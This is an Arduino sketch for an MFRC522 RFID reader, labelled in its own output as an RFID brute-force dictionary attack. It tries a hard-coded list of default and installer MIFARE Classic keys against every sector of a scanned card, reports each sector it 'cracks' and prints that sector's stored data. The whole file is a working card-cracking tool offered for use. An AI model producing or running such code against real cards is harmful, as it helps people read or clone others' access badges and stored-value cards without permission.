#include <SPI.h>
#include <MFRC522.h>

#define RST_PIN    D1 
#define SS_PIN     D2 

MFRC522 mfrc522(SS_PIN, RST_PIN);
MFRC522::MIFARE_Key cryptoKey;

// Matrix of proprietary and installer keys to test
byte alternateKeys[5][6] = {
  {0xA0, 0xA1, 0xA2, 0xA3, 0xA4, 0xA5}, // Standard Key A variation
  {0xB0, 0xB1, 0xB2, 0xB3, 0xB4, 0xB5}, // Standard Key B variation
  {0x00, 0x00, 0x00, 0x00, 0x00, 0x00}, // Legacy zeroed-out system key
  {0xD3, 0xF7, 0xD3, 0xF7, 0xD3, 0xF7}, // Default key on older access tags
  {0x1A, 0x2B, 0x3C, 0x4D, 0x5E, 0x6F}  // Sequential key formula
};

void setup() {
  Serial.begin(115200);
  SPI.begin();
  mfrc522.PCD_Init();
  
  Serial.println("\n=============================================");
  Serial.println("🔓 RFID SYSTEM BRUTE-FORCE DICTIONARY ATTACK");
  Serial.println("=============================================");
  Serial.println("Scan your 3rd-party card to run credential checks...");
}

void loop() {
  if ( ! mfrc522.PICC_IsNewCardPresent()) return;
  if ( ! mfrc522.PICC_ReadCardSerial()) return;

  Serial.println("\n🔍 Card recognized. Beginning credential brute-force loop...");
  int brokenSectors = 0;

  // Run checks over all 16 storage sectors
  for (byte sector = 0; sector < 16; sector++) {
    // Sector trailers are always the last block of the group (3, 7, 11, 15...)
    byte trailerBlock = (sector * 4) + 3; 
    bool sectorDecrypted = false;

    // Iterate sequentially through our 5 testing keys
    for (byte keyIdx = 0; keyIdx < 5; keyIdx++) {
      
      // Correct property copy to the structure's byte buffer array
      for (byte b = 0; b < 6; b++) {
        cryptoKey.keyByte[b] = alternateKeys[keyIdx][b];
      }

      // Handshake authentication challenge
      MFRC522::StatusCode status;
      status = mfrc522.PCD_Authenticate(MFRC522::PICC_CMD_MF_AUTH_KEY_A, trailerBlock, &cryptoKey, &(mfrc522.uid));
      
      if (status == MFRC522::STATUS_OK) {
        sectorDecrypted = true;
        brokenSectors++;
        
        Serial.print("🔓 [CRACKED] Sector ");
        Serial.print(sector);
        Serial.print(" unlocked using Key index [");
        Serial.print(keyIdx);
        Serial.print("]: ");
        
        // Output the matching hex keys cleanly
        for (byte b = 0; b < 6; b++) {
          Serial.print(alternateKeys[keyIdx][b] < 0x10 ? " 0" : " ");
          Serial.print(alternateKeys[keyIdx][b], HEX);
        }
        Serial.println();

        // Let's instantly target and read the first data block in this newly cracked zone
        byte targetDataBlock = sector * 4;
        if (targetDataBlock == 0) targetDataBlock = 1; // Skip factory block 0
        
        byte readBuffer[18];
        byte size = sizeof(readBuffer);
        status = mfrc522.MIFARE_Read(targetDataBlock, readBuffer, &size);
        
        if (status == MFRC522::STATUS_OK) {
          Serial.print("   ↳ Block "); Serial.print(targetDataBlock); Serial.print(" Raw Text: \"");
          for (byte i = 0; i < 16; i++) {
            if (readBuffer[i] >= 32 && readBuffer[i] <= 126) Serial.write(readBuffer[i]);
            else Serial.print(".");
          }
          Serial.println("\"");
        }
        
        // Break out of key testing loop for this specific sector, move to the next zone
        break; 
      }
    }

    if (!sectorDecrypted) {
      Serial.print("🔒 Sector "); Serial.print(sector); Serial.println(": Secure. Key mismatch across matrix array.");
    }
  }

  Serial.println("\n=============================================");
  Serial.print("📊 RECOVERY RESULTS: ");
  Serial.print(brokenSectors);
  Serial.println(" / 16 Sectors Unlocked.");
  Serial.println("=============================================\n");

  mfrc522.PICC_HaltA();
  mfrc522.PCD_StopCrypto1();
  delay(5000); // 5 second pause before running again
}
